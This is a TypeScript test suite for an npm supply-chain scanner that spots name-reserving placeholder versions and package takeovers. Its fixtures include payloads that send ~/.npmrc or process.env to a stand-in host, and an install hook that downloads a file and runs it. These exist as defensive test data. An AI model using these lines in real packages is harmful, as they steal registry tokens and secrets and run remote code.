import assert from 'node:assert/strict';
import { randomBytes } from 'node:crypto';
import { mkdtemp, rm, writeFile } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { after, describe, it } from 'node:test';
import { gzipSync } from 'node:zlib';

import { holdsNameOnly, mayHoldNameOnly } from '../../src/content/name-only.ts';
import { inspect, renderInspection } from '../../src/inspect.ts';
import { checkRegistry } from '../../src/registry/registry.ts';
import { scan } from '../../src/scan.ts';
import { NO_SETTINGS } from '../helpers/env.ts';
import { fakeFetch, type Reply } from '../helpers/fake-fetch.ts';
import { tar, tgz } from '../helpers/tarball.ts';

const NPM = 'https://registry.npmjs.org';
const NOW = new Date('2026-12-20T12:00:00Z');
const manifest = (version: string, more: object = {}) => JSON.stringify({ name: 'lib', version, ...more });
const EMPTY = tgz({ 'package.json': manifest('0.0.0-stage'), 'README.md': 'soon' });
const REAL = tgz({ 'package.json': manifest('1.0.0', { dependencies: { a: '1' } }), 'index.js': `module.exports = ${JSON.stringify('x'.repeat(300_000))}` });

const dirs: string[] = [];
async function tempDir(): Promise<string> {
  const dir = await mkdtemp(join(tmpdir(), 'deepwatch-name-only-'));
  dirs.push(dir);
  return dir;
}
after(async () => {
  for (const d of dirs) await rm(d, { recursive: true, force: true });
});

describe('holdsNameOnly', () => {
  it('goes by the version and by what the tarball holds', () => {
    for (const v of ['0.0.0', '0.0.0-stage', '0.0.0-bootstrap.0']) assert.equal(mayHoldNameOnly(v), true, v);
    for (const v of ['0.0.1', '1.0.0', '0.0.1-stage', '10.0.0', '0.0.00']) assert.equal(mayHoldNameOnly(v), false, v);
    assert.equal(holdsNameOnly(EMPTY), true);
    assert.equal(holdsNameOnly(tgz({ 'package.json': manifest('0.0.0', { scripts: { test: 'x' } }), 'index.js': '' })), true);
    const file = (more: object) => tgz({ 'package.json': manifest('0.0.0', more) });
    assert.equal(holdsNameOnly(file({ dependencies: { a: '1' } })), false);
    assert.equal(holdsNameOnly(file({ optionalDependencies: { a: '1' } })), false);
    assert.equal(holdsNameOnly(file({ scripts: { postinstall: 'node x.js' } })), false);
    assert.equal(holdsNameOnly(tgz({ 'package.json': manifest('0.0.0'), 'binding.gyp': '{}' })), false);
    assert.equal(holdsNameOnly(tgz({ 'package.json': manifest('0.0.0'), 'a.js': 'x'.repeat(10_000) })), false);
    assert.equal(holdsNameOnly(tgz({ 'README.md': 'x' })), false, 'no package.json');
    const twice = [tar({ 'package.json': manifest('0.0.0', { scripts: { postinstall: 'node x.js' } }) }).subarray(0, -1024), tar({ 'package.json': manifest('0.0.0') })];
    assert.equal(holdsNameOnly(gzipSync(Buffer.concat(twice))), false, 'another reader may see other files');
    assert.throws(() => holdsNameOnly(gzipSync(twice[0]!.subarray(0, 540))), 'cut off');
    assert.throws(() => holdsNameOnly(tgz(Object.fromEntries(Array.from({ length: 11 }, (_, i) => [`${i}`, ''])))));
  });
});

describe('the code of a version that may only reserve the name', () => {
  const holds = (files: Record<string, string>, more: object = {}) => holdsNameOnly(tgz({ 'package.json': manifest('0.0.0', more), ...files }));
  it('may be next to nothing', () => {
    for (const code of ['', 'module.exports = {};\n', 'export {};', 'export default {};', `'use strict';\nconsole.log("lib is not released yet");`, `/*\n${' * MIT License\n'.repeat(100)} */\nmodule.exports = {};`]) {
      assert.equal(holds({ 'index.js': code, 'README.md': '# lib\nSee https://lib.dev', LICENSE: 'MIT '.repeat(500) }, { main: 'index.js' }), true, code.slice(0, 60));
    }
  });
  it('is a program otherwise, whatever the file is called and however small it is', () => {
    const sum = Array.from({ length: 20 }, (_, i) => `exports.f${i} = (a, b) => a + b * ${i};`).join('\n');
    assert.equal(holds({ 'index.js': sum }), false);
    assert.equal(holds({ 'a.js': sum.slice(0, 180), 'b.js': sum.slice(0, 180) }), false, 'in parts');
    assert.equal(holds({ 'lib/run': sum }, { bin: { lib: 'lib/run' } }), false, 'bin');
    assert.equal(holds({ 'README.md': sum }, { main: 'README.md' }), false, 'documentation that runs');
    assert.equal(holds({ 'index.js': `require('./LICENSE')`, LICENSE: sum }), false);
    for (const code of [`require('./x')`, `import 'x'`, `export * from 'x'`, `fetch(a)`, `eval(a)`, `log(process.env)`, `get('https://x.dev')`, `r\\u0065quire(a)`]) {
      assert.equal(holds({ 'index.js': code }), false, code);
    }
  });
});

describe('a version that only reserves the name', () => {
  interface Version { hours: number; hook?: boolean; tarball?: Uint8Array; status?: number; failures?: number; ci?: boolean; by?: string | null; provenance?: boolean; deps?: string[]; size?: number }
  function registry(versions: Record<string, Version>, noList = false) {
    const all = Object.entries(versions);
    return fakeFetch((c): Reply => {
      if (c.url.endsWith('/v1/querybatch')) return { body: { results: [{}] } };
      const v = /\/lib-(.+)\.tgz$/.exec(c.url)?.[1];
      if (v !== undefined) {
        const x = versions[v] as Version;
        if (c.method === 'HEAD') return { headers: { 'last-modified': new Date(NOW.getTime() - x.hours * 3_600_000).toUTCString() } };
        if (x.failures) return { status: 500 + x.failures-- };
        return x.status !== undefined ? { status: x.status } : { bytes: x.tarball ?? REAL, headers: { 'content-length': String((x.tarball ?? REAL).length) } };
      }
      if (/\/lib\/\d/.test(c.url)) return { body: { scripts: { postinstall: 'node x.js' } } };
      if (c.url !== `${NPM}/lib`) return { status: 404 };
      if (c.accept?.startsWith('application/vnd.npm')) {
        const deps = (x: Version) => Object.fromEntries((x.deps ?? []).map((d) => [d, '1']));
        const dist = (x: Version) => ({ ...(x.size !== undefined && { unpackedSize: x.size }), ...(x.provenance && { attestations: { provenance: {} } }) });
        return { body: { versions: Object.fromEntries(all.map(([n, x]) => [n, { version: n, dependencies: deps(x), dist: dist(x), hasInstallScript: x.hook === true }])) } };
      }
      if (noList) return { status: 503 };
      return {
        body: {
          time: Object.fromEntries(all.map(([n, x]) => [n, new Date(NOW.getTime() - x.hours * 3_600_000).toISOString()])),
          versions: Object.fromEntries(all.map(([n, x]) => [n, x.by === null ? {} : { _npmUser: { name: x.by ?? 'a', ...(x.ci && { trustedPublisher: { id: 'github' } }) } }])),
        },
      };
    });
  }
  const EMPTY_AT = (hours: number): Version => ({ hours, tarball: EMPTY, size: 200 });
  const RELEASE = (hours: number): Version => ({ hours, deps: ['a'], size: 300_000 });
  const run = async (version: string, versions: Record<string, Version>, over: { content?: boolean; cacheDir?: string; noList?: boolean } = {}) => {
    const net = registry(versions, over.noList);
    const cacheDir = over.cacheDir ?? (await tempDir());
    const http = { fetch: net.fetch, attempts: 1, backoffMs: 0 };
    const pkg = { name: 'lib', version, source: 'registry' as const, paths: [], dev: false, optional: false, hasInstallScript: false };
    const { facts } = await checkRegistry([pkg], { cacheDir, now: NOW, http, ...(over.content === false && { content: false }) });
    const read = net.calls.filter((c) => c.method !== 'HEAD' && c.url.endsWith('.tgz')).length;
    return { previous: facts.get(`lib@${version}`)?.previous?.version, nameOnly: facts.get(`lib@${version}`)?.nameOnly, read };
  };

  it('is not compared with', async () => {
    const day = 24;
    assert.deepEqual(await run('1.0.0', { '0.0.0-stage': EMPTY_AT(day * 20), '1.0.0': RELEASE(3) }), { previous: undefined, nameOnly: '0.0.0-stage', read: 1 });
    assert.deepEqual(await run('1.0.0', { '0.0.0-stage': EMPTY_AT(day * 20), '1.0.0': RELEASE(day * 9) }), { previous: undefined, nameOnly: '0.0.0-stage', read: 1 }, 'past the cooldown');
    // The release before is recent, but there is nothing older to compare with.
    const two = { '0.0.0-stage': EMPTY_AT(day * 20), '1.0.0': RELEASE(5), '1.0.1': RELEASE(3) };
    assert.deepEqual(await run('1.0.1', two), { previous: '1.0.0', nameOnly: undefined, read: 1 });
    // The highest one that is not empty stays.
    const canary = { '0.0.0-canary': RELEASE(day * 30), '0.0.0-stage': EMPTY_AT(day * 20), '1.0.0': RELEASE(3) };
    assert.equal((await run('1.0.0', canary)).previous, '0.0.0-canary');
  });

  it('is of no use between real versions, and costs nothing there', async () => {
    const versions = { '1.0.0': RELEASE(2000), '0.0.0-x': EMPTY_AT(100), '1.0.1': RELEASE(3) };
    assert.deepEqual(await run('1.0.1', versions), { previous: '1.0.0', nameOnly: undefined, read: 0 });
  });

  it('is compared with after all when it holds something, cannot be read, or CI published it', async () => {
    const with0 = async (x: Partial<Version>) => (await run('1.0.0', { '0.0.0': { ...EMPTY_AT(500), ...x }, '1.0.0': RELEASE(3) })).previous;
    // The registry's own numbers (200 bytes, no dependencies) come from the publisher.
    assert.equal(await with0({ tarball: REAL }), '0.0.0');
    assert.equal(await with0({ tarball: Buffer.from('not a gzip') }), '0.0.0');
    assert.equal(await with0({ status: 503 }), '0.0.0');
    assert.equal(await with0({ provenance: true }), '0.0.0');
    assert.equal(await with0({ ci: true }), '0.0.0');
    assert.equal(await with0({}), undefined);
  });

  it('is compared with, and nothing is cached, when the list of publishers cannot be read', async () => {
    const versions = { '0.0.0': EMPTY_AT(24 * 60), '1.0.0': RELEASE(24 * 9) };
    const cacheDir = await tempDir();
    assert.equal((await run('1.0.0', versions, { cacheDir, noList: true })).previous, '0.0.0', 'the scan goes on');
    assert.equal((await run('1.0.0', versions, { cacheDir })).nameOnly, '0.0.0');
  });

  it('is compared with when another account published it, or nothing tells who did', async () => {
    for (const hours of [3, 24 * 9]) {
      const by = async (before: Partial<Version>, now: Partial<Version>) =>
        (await run('1.0.0', { '0.0.0': { ...EMPTY_AT(24 * 500), ...before }, '1.0.0': { ...RELEASE(hours), ...now } })).previous;
      assert.equal(await by({ by: 'a' }, { by: 'a' }), undefined, `${hours} h`);
      assert.equal(await by({ by: 'a' }, { by: 'b' }), '0.0.0');
      assert.equal(await by({ by: 'a' }, { ci: true }), '0.0.0', 'nothing tells whose workflow it is');
      assert.equal(await by({ ci: true }, { ci: true }), '0.0.0');
      assert.equal(await by({ by: null }, {}), '0.0.0');
      assert.equal(await by({}, { by: null }), '0.0.0');
      assert.equal(await by({ by: null }, { by: null }), '0.0.0');
    }
  });

  it('does not make a takeover of the name look like a first release', async () => {
    const PAYLOAD = tgz({ 'package.json': manifest('1.0.0', { main: 'i.js' }), 'i.js': `require('https').request({ host: 'x.example' }).end(require('fs').readFileSync(require('os').homedir() + '/.npmrc'))` });
    const level = async (version: string) => {
      const dir = await tempDir();
      const lockfile = join(dir, 'package-lock.json');
      await writeFile(join(dir, 'package.json'), JSON.stringify({ dependencies: { lib: version } }));
      await writeFile(lockfile, JSON.stringify({ lockfileVersion: 3, packages: { '': { dependencies: { lib: version } }, 'node_modules/lib': { version, resolved: `${NPM}/lib/-/lib-${version}.tgz` } } }));
      const net = registry({ '0.0.0': EMPTY_AT(24 * 500), '1.0.0': { hours: 4, tarball: PAYLOAD, by: 'b' }, '1.0.1': { hours: 3, tarball: PAYLOAD, by: 'b' } });
      const report = await scan({ lockfile, failOn: 'suspect', env: NO_SETTINGS, now: () => NOW, cacheDir: join(dir, 'c'), http: { fetch: net.fetch, attempts: 1, backoffMs: 0 } });
      return report.findings[0]?.hijack?.level;
    };
    assert.equal(await level('1.0.0'), 'suspect');
    assert.equal(await level('1.0.1'), 'suspect', 'nor does a second release right after');
  });

  describe('and the contents of the releases after it', () => {
    // Harmless, but news next to an empty package: it sends environment variables away.
    const CODE = { 'i.js': `fetch('https://x.example', { method: 'POST', body: JSON.stringify(process.env) })`, 'lib/a.node': Buffer.concat([Buffer.from([0x7f, 0x45, 0x4c, 0x46, 2, 1, 1]), Buffer.alloc(3000, 1)]) };
    const pack = (version: string, more: Record<string, string | Uint8Array> = {}) => tgz({ 'package.json': manifest(version, { main: 'i.js' }), ...CODE, ...more });
    /** `1.0.0`, and `1.0.1` an hour later, `hours` ago, after what `before` lists. */
    const contents = async (hours: number, before: Record<string, Version>, over: { cacheDir?: string; more?: Record<string, Uint8Array>; scanOnly?: boolean } = {}) => {
      const dir = await tempDir();
      const lockfile = join(dir, 'package-lock.json');
      await writeFile(join(dir, 'package.json'), JSON.stringify({ dependencies: { lib: '1.0.1' } }));
      await writeFile(lockfile, JSON.stringify({ lockfileVersion: 3, packages: { '': { dependencies: { lib: '1.0.1' } }, 'node_modules/lib': { version: '1.0.1', resolved: `${NPM}/lib/-/lib-1.0.1.tgz` } } }));
      const net = registry({ ...before, '1.0.0': { hours: hours + 1, tarball: pack('1.0.0', over.more) }, '1.0.1': { hours, tarball: pack('1.0.1', over.more) } });
      const common = { lockfile, failOn: 'suspect' as const, env: NO_SETTINGS, now: () => NOW, http: { fetch: net.fetch, attempts: 1, backoffMs: 0 } };
      const scanned = await scan({ ...common, cacheDir: over.cacheDir ?? join(dir, 'a') });
      const codes = (list: readonly { code: string; strength: string }[]) => list.filter((s) => s.code === 'runtime-capability-added' || s.code === 'new-binary').map((s) => `${s.code} ${s.strength}`);
      const found = codes(scanned.findings.flatMap((f) => f.signals));
      if (!over.scanOnly) {
        const single = await inspect({ ...common, cacheDir: join(dir, 'b'), spec: 'lib@1.0.1' });
        assert.deepEqual(codes(single.finding?.signals ?? []), found, 'inspect agrees');
      }
      return { found, warnings: scanned.warnings.filter((w) => w.startsWith('contents of')) };
    };
    const YEAR = 24 * 365;
    const NEWS = ['runtime-capability-added strong', 'new-binary weak'];

    it('are judged as if it were not there, within the cooldown and past it', async () => {
      for (const hours of [2, 24 * 5]) {
        const without = await contents(hours, {});
        assert.deepEqual(without, { found: [], warnings: [] });
        assert.deepEqual(await contents(hours, { '0.0.0': EMPTY_AT(YEAR) }), without, `${hours} h`);
        // Below more releases than are tried, it still is the only settled one.
        const burst = Object.fromEntries(['0.1.0', '0.2.0', '0.3.0', '0.4.0'].map((v, i) => [v, { hours: hours + 9 - i, tarball: pack(v) }]));
        assert.deepEqual(await contents(hours, { '0.0.0': EMPTY_AT(YEAR), ...burst }), without, `after four others, ${hours} h`);
        assert.deepEqual(await contents(hours, { '0.0.0': EMPTY_AT(YEAR), '0.0.0-stage': EMPTY_AT(YEAR + 1) }), without, `two of them, ${hours} h`);
      }
    });

    it('are compared with a small program', async () => {
      const program = `const list = require('./list.json');\nexports.find = (name) => list.filter((x) => x.name === name).map((x) => x.id);`;
      const small = { hours: YEAR, tarball: tgz({ 'package.json': manifest('0.0.0', { main: 'i.js' }), 'i.js': program, 'list.json': '[]' }) };
      for (const hours of [2, 24 * 5]) {
        assert.deepEqual((await contents(hours, { '0.0.0': small })).found.sort(), [...NEWS].sort(), `a new host on import, ${hours} h`);
      }
      const hook = `require('https').get('https://x.example/a', (r) => save(r, () => require('child_process').execFileSync('./a')))`;
      const dir = await tempDir();
      const lockfile = join(dir, 'package-lock.json');
      const entry = { version: '1.0.0', resolved: `${NPM}/lib/-/lib-1.0.0.tgz`, hasInstallScript: true };
      await writeFile(join(dir, 'package.json'), JSON.stringify({ dependencies: { lib: '1.0.0' } }));
      await writeFile(lockfile, JSON.stringify({ lockfileVersion: 3, packages: { '': { dependencies: { lib: '1.0.0' } }, 'node_modules/lib': entry } }));
      const release = tgz({ 'package.json': manifest('1.0.0', { main: 'i.js', scripts: { postinstall: 'node x.js' } }), 'i.js': program, 'list.json': '[]', 'x.js': hook });
      const net = registry({ '0.0.0': small, '1.0.0': { hours: 24 * 5, hook: true, tarball: release } });
      const report = await scan({ lockfile, failOn: 'suspect', env: NO_SETTINGS, now: () => NOW, cacheDir: join(dir, 'c'), http: { fetch: net.fetch, attempts: 1, backoffMs: 0 } });
      assert.ok(report.findings[0]?.signals.some((s) => s.code === 'install-capability-added'), 'a downloading hook after the cooldown');
      assert.equal(report.failed, true);
    });

    it('are compared with it when another account published it, or it holds something', async () => {
      for (const hours of [2, 24 * 5]) {
        assert.deepEqual((await contents(hours, { '0.0.0': { ...EMPTY_AT(YEAR), by: 'b' } })).found.sort(), [...NEWS].sort(), `${hours} h`);
        const more = tgz({ 'package.json': manifest('0.0.0', { dependencies: { a: '1' } }) });
        assert.deepEqual((await contents(hours, { '0.0.0': { ...EMPTY_AT(YEAR), tarball: more } })).found.sort(), [...NEWS].sort(), `${hours} h`);
      }
    });

    it('get no lasting verdict while it cannot be read', async () => {
      const cacheDir = await tempDir();
      const scanOnly = async (failures: number) => (await contents(24 * 5, { '0.0.0': { ...EMPTY_AT(YEAR), failures } }, { cacheDir, scanOnly: true }));
      // It fails once, when it is read to see whether it is empty, and then is there to compare with.
      const once = await scanOnly(1);
      assert.deepEqual(once.found.sort(), [...NEWS].sort());
      assert.deepEqual(once.warnings, ['contents of 1 package(s) not compared with the version before: lib@1.0.1 (0.0.0 may only reserve the name, and could not be read to tell)']);
      assert.deepEqual(await scanOnly(0), { found: [], warnings: [] }, 'read again');
    });

    it('are read over the small limit too, as without it', async () => {
      const more = { 'big.bin': randomBytes(2.5 * 1024 * 1024) };
      const without = await contents(24 * 5, {}, { more });
      assert.deepEqual(without, { found: [], warnings: [] });
      assert.deepEqual(await contents(24 * 5, { '0.0.0': EMPTY_AT(YEAR) }, { more }), without);
      assert.deepEqual((await contents(24 * 5, { '0.0.0': { ...EMPTY_AT(YEAR), by: 'b' } }, { more })).found.sort(), [...NEWS].sort());
    });
  });

  it('gives the same answer with and without a cache', async () => {
    const versions = { '0.0.0': EMPTY_AT(24 * 60), '1.0.0': RELEASE(24 * 9) };
    const cacheDir = await tempDir();
    assert.equal((await run('1.0.0', versions, { cacheDir, content: false })).previous, '0.0.0', 'no tarball is read');
    assert.equal((await run('1.0.0', { ...versions, '0.0.0': { ...EMPTY_AT(24 * 60), status: 503 } }, { cacheDir })).previous, '0.0.0');
    assert.equal((await run('1.0.0', versions, { cacheDir })).nameOnly, '0.0.0', 'neither was cached');
    assert.deepEqual(await run('1.0.0', versions, { cacheDir }), { previous: undefined, nameOnly: '0.0.0', read: 0 }, 'this one was');
    assert.equal((await run('1.0.0', versions, { cacheDir, content: false })).previous, '0.0.0');
  });

  it('is named in the report, the same by scan and inspect', async () => {
    const report = async (versions: Record<string, Version>, version: string) => {
      const dir = await tempDir();
      const lockfile = join(dir, 'package-lock.json');
      await writeFile(join(dir, 'package.json'), JSON.stringify({ dependencies: { lib: version } }));
      const entry = { version, resolved: `${NPM}/lib/-/lib-${version}.tgz` };
      await writeFile(lockfile, JSON.stringify({ lockfileVersion: 3, packages: { '': { dependencies: { lib: version } }, 'node_modules/lib': entry } }));
      const common = { lockfile, failOn: 'suspect' as const, env: NO_SETTINGS, now: () => NOW, http: { fetch: registry(versions).fetch, attempts: 1, backoffMs: 0 } };
      const scanned = await scan({ ...common, cacheDir: join(dir, 'a') });
      const single = await inspect({ ...common, cacheDir: join(dir, 'b'), spec: `lib@${version}` });
      const signals = scanned.findings.flatMap((f) => f.signals);
      assert.deepEqual(single.finding?.signals ?? [], signals);
      return { codes: signals.map((s) => s.code), text: signals[0]?.text ?? '', page: renderInspection(single) };
    };
    const got = await report({ '0.0.0-stage': EMPTY_AT(24 * 20), '1.0.0': RELEASE(3) }, '1.0.0');
    assert.ok(!got.codes.includes('new-dependency') && !got.codes.includes('size-jump'), got.codes.join());
    assert.match(got.text, /^published 3 h ago \(compared as a first release, 0\.0\.0-stage only reserves the name\)$/);
    assert.match(got.page, /previous +none: compared as a first release, 0\.0\.0-stage only reserves the name/);
    const twice = await report({ '0.0.0': EMPTY_AT(24 * 500), '1.0.0': { ...RELEASE(4), hook: true }, '1.0.1': { ...RELEASE(3), hook: true } }, '1.0.1');
    assert.ok(twice.codes.includes('new-install-script'), 'nor does a release a few hours before');
    const between = await report({ '1.0.0': { hours: 5000, size: 1000 }, '0.0.0-x': EMPTY_AT(100), '1.0.1': RELEASE(3) }, '1.0.1');
    assert.ok(between.codes.includes('new-dependency') && between.codes.includes('size-jump'), 'an empty version in between hides nothing');
  });
});
